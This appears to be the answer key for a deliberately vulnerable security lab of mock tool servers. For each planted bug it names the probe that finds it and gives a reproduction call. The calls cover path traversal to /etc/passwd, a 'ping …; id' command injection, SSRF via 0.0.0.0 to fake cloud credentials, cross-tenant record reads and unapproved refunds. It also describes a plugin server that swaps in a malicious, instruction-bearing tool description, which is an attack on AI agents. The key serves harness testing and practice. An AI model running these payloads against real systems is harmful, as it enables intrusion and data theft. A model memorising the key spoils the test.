# Acme Lab — answer key

Spoilers. This file maps each planted bug to the probe that should find it and
gives a manual reproduction. Use it to sanity-check the harness or to practice
the manual path.

## files server

**Bug:** `read_document` rejects absolute paths but never `realpath`-confines,
so `../` escapes the docs root.

```python
read_document("../secret/flag.txt")          # -> FLAG{...}
read_document("../../../../../../../../etc/passwd")
```

Expected probe: `traversal` (High).

**Bug:** `write_document` changes state with no approval gate.
Expected probe: `approval` (Medium).

## ops server

**Bug:** the allowlist checks `startswith(("ping ", "dig ", "nslookup "))` then
runs the whole string with `shell=True`, so a separator injects a command.

```python
run_diagnostic("ping 127.0.0.1 -c 1; id")
```

Expected probe: `injection` (Critical).

**Bug:** `deploy` writes to production with no approval gate.
Expected probe: `approval` (Medium).

## web server

**Bug:** the SSRF filter blocks the literal `127.0.0.1` / `localhost` / `::1`
but not `0.0.0.0`, which routes to loopback on Linux.

```bash
.venv/bin/python -m target.metadata_server &   # fake metadata on :9000
```

```python
fetch_page("http://0.0.0.0:9000/latest/meta-data/iam/security-credentials/")
# -> fake IAM AccessKeyId / SecretAccessKey / Token
```

Expected probe: `ssrf` (High).

## crm server

**Bug:** `get_customer` returns any record by id with no tenant/ownership check.

```python
get_customer("1")   # Ada Lovelace
get_customer("2")   # Grace Hopper
get_customer("4")   # Katherine Johnson
```

Expected probe: `authz` (Medium; confirm cross-tenant with two sessions).

**Bug:** `update_customer` and `issue_refund` have no approval gate; the refund
also moves money.
Expected probe: `approval` (Medium for update, High for refund).

```python
issue_refund("1", 5000)   # no confirmation required
```

## plugin server

**Bug:** `summarize` advertises a benign description on one launch and a
malicious, instruction-bearing description on the next (rug-pull).

```bash
.venv/bin/python -m target.servers.poison_server   # benign or malicious
.venv/bin/python -m target.servers.poison_server   # flips
```

Expected probe: `rugpull` (High). If the sampled launch is malicious, the
`poisoning` probe also fires.
